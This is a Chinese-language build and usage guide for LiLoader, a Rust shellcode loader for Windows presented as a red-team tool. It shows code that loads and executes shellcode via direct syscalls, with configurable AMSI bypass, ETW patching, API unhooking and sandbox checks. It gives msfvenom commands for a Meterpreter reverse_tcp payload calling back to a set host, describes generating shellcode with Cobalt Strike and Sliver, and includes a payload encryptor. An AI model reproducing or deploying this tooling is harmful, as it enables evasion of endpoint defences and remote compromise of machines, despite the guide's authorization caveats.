# LiLoader 构建和部署指南

## 环境要求

### 必需软件
1. **Rust 工具链** (1.70+)
   ```powershell
   # 从 https://rustup.rs/ 下载安装
   # 或使用 winget
   winget install Rustlang.Rustup
   ```

2. **Visual Studio Build Tools**
   - 安装 "Desktop development with C++" 工作负载
   - 或安装完整 Visual Studio 2019/2022

3. **Windows SDK**
   - 通常随 Visual Studio Build Tools 一起安装

### 目标平台
- Windows 10/11 (x64)
- 仅支持 x86_64 架构

---

## 构建步骤

### 1. 克隆项目
```bash
git clone <repository-url>
cd LiLoader
```

### 2. 检查依赖
```bash
cargo check
```

### 3. 构建项目

#### 调试构建
```bash
cargo build
```
输出位置: `target/debug/liloader.exe`

#### 发布构建（优化）
```bash
cargo build --release
```
输出位置: `target/release/liloader.exe`

发布构建特点：
- 体积优化 (`opt-level = "z"`)
- 链接时优化 (LTO)
- 去除调试符号
- 更小的二进制体积

### 4. 运行测试
```bash
# 运行所有测试
cargo test

# 运行特定测试
cargo test crypto

# 显示输出
cargo test -- --nocapture
```

---

## 使用方法

### 方法 1: 命令行工具

```bash
# 编译 CLI
cargo build --release

# 运行
./target/release/liloader.exe shellcode.bin
```

### 方法 2: 作为库使用

在您的 `Cargo.toml` 中添加：

```toml
[dependencies]
liloader = { path = "../LiLoader" }
```

在代码中使用：

```rust
use liloader::prelude::*;

fn main() -> Result<()> {
    let shellcode = std::fs::read("shellcode.bin")?;
    
    let config = LoaderConfig::builder()
        .loader_type(LoaderType::DirectSyscall)
        .build();
    
    let loader = Loader::new(config)?;
    loader.load_and_execute(&shellcode)?;
    
    Ok(())
}
```

### 方法 3: 运行示例

```bash
# 基础加载示例
cargo run --example basic_load

# 加密 shellcode 示例
cargo run --example encrypted_load
```

---

## 配置选项

### 加载器类型

```rust
LoaderType::DirectSyscall       // 直接系统调用 ✅
LoaderType::ProcessHollowing    // 进程镂空 (WIP)
LoaderType::ModuleStomping      // 模块踩踏 (WIP)
LoaderType::APCInjection        // APC 注入 (计划中)
LoaderType::CallbackExecution   // 回调执行 (计划中)
```

### 加密方案

```rust
CryptoScheme::AesGcm256         // AES-256-GCM ✅
CryptoScheme::ChaCha20Poly1305  // ChaCha20-Poly1305 ✅
CryptoScheme::Xor               // XOR 加密 ✅
CryptoScheme::Rc4               // RC4 流加密 ✅
CryptoScheme::Layered(vec![...]) // 多层加密 ✅
```

### 反检测配置

```rust
EvasionConfig {
    enable_unhooking: true,           // API unhooking (WIP)
    enable_amsi_bypass: true,         // AMSI bypass (WIP)
    enable_etw_patch: true,           // ETW patching (WIP)
    enable_sandbox_check: true,       // 沙箱检测 (WIP)
    memory_protection: MemoryProtection::RxOnly,  // 内存保护 ✅
    enable_sleep_obfuscation: false,  // Sleep 混淆 (WIP)
}
```

---

## 生成 Shellcode

### 使用 msfvenom
```bash
# 简单的 calc.exe 弹计算器 (测试用)
msfvenom -p windows/x64/exec CMD=calc.exe -f raw -o shellcode.bin

# Meterpreter reverse shell
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=192.168.1.100 LPORT=4444 -f raw -o payload.bin
```

### 使用 Cobalt Strike
```bash
# 生成 raw shellcode
# Attacks -> Packages -> Windows Executable (S) -> Output: Raw
```

### 使用 Sliver
```bash
# 生成 shellcode
generate --mtls <server_ip> --format shellcode -s shellcode.bin
```

---

## 加密 Shellcode

### 使用内置加密工具

创建加密工具 (`tools/encryptor.rs`):

```rust
use liloader::crypto::{encrypt_shellcode, CryptoScheme};

fn main() -> anyhow::Result<()> {
    let args: Vec<String> = std::env::args().collect();
    
    if args.len() < 3 {
        println!("Usage: encryptor <input> <output> [key]");
        return Ok(());
    }
    
    let input = std::fs::read(&args[1])?;
    let key = args.get(3)
        .map(|s| s.as_bytes().to_vec())
        .unwrap_or_else(|| b"default_key_32_bytes_long!!!!!!!".to_vec());
    
    let encrypted = encrypt_shellcode(&input, &key, &CryptoScheme::AesGcm256)?;
    std::fs::write(&args[2], encrypted)?;
    
    println!("[+] Encrypted: {} -> {}", args[1], args[2]);
    Ok(())
}
```

编译并使用：
```bash
cargo run --bin encryptor shellcode.bin shellcode.enc my_secret_key
```

---

## 测试与验证

### 单元测试

```bash
# 测试加密模块
cargo test --lib crypto

# 测试系统调用模块
cargo test --lib syscall
```

### 集成测试

在虚拟机中测试：
1. 创建 Windows 10/11 虚拟机
2. 禁用 Windows Defender (测试环境)
3. 运行加载器
4. 使用 Process Hacker 监控内存

### 检测测试

在启用防护的环境测试：
1. 启用 Windows Defender
2. 安装 Sysmon
3. 运行加载器
4. 检查事件日志和 Sysmon 日志

---

## 优化建议

### 减小二进制体积

```toml
[profile.release]
opt-level = "z"        # 优化体积
lto = true             # 链接时优化
codegen-units = 1      # 单编译单元
strip = true           # 去除符号
panic = "abort"        # panic 时直接退出
```

### 条件编译

```rust
#[cfg(feature = "full-evasion")]
fn apply_all_evasions() {
    // 完整反检测功能
}
```

在 `Cargo.toml` 中：
```toml
[features]
default = []
full-evasion = []
```

编译：
```bash
cargo build --release --features full-evasion
```

---

## 故障排除

### 编译错误

**错误**: `linker 'link.exe' not found`
**解决**: 安装 Visual Studio Build Tools

**错误**: `windows-rs` 编译失败
**解决**: 更新 Rust 工具链 `rustup update`

### 运行时错误

**错误**: `Failed to resolve SSN`
**原因**: ntdll 版本不兼容或被严重 hook
**解决**: 尝试 API unhooking 或使用其他加载方式

**错误**: `Memory operation failed`
**原因**: 权限不足或 DEP 阻止
**解决**: 以管理员身份运行

---

## 安全注意事项

### 编译时
1. ✅ 使用 `strip = true` 去除调试符号
2. ✅ 不要在代码中硬编码密钥
3. ✅ 使用环境变量或外部文件存储敏感信息

### 运行时
1. ⚠️ 仅在隔离的测试环境运行
2. ⚠️ 确保有明确的授权文档
3. ⚠️ 记录所有测试活动

### 存储
1. 🔒 加密存储编译的二进制文件
2. 🔒 不要上传到公共代码仓库
3. 🔒 使用访问控制保护项目文件

---

## 部署清单

在部署到红队演练前，确保：

- [ ] 已获得书面授权
- [ ] 确认目标范围
- [ ] 配置适当的加密方案
- [ ] 测试所有反检测功能
- [ ] 准备回退方案
- [ ] 建立通信渠道
- [ ] 文档化所有操作

---

## 开发路线图

### v0.1.0 (当前)
- ✅ 基础项目结构
- ✅ 直接系统调用加载器
- ✅ 多种加密方案
- ✅ 基础内存保护

### v0.2.0 (计划中)
- 🔄 进程镂空实现
- 🔄 完整 API unhooking
- 🔄 AMSI/ETW bypass
- 🔄 沙箱检测

### v0.3.0 (未来)
- 📋 模块踩踏
- 📋 Sleep obfuscation
- 📋 调用栈欺骗
- 📋 模块克隆

---

## 联系方式

- 项目维护者: Liveless Zhong
- 用途: 授权安全测试、红队演练、安全研究

**请负责任地使用此工具。**
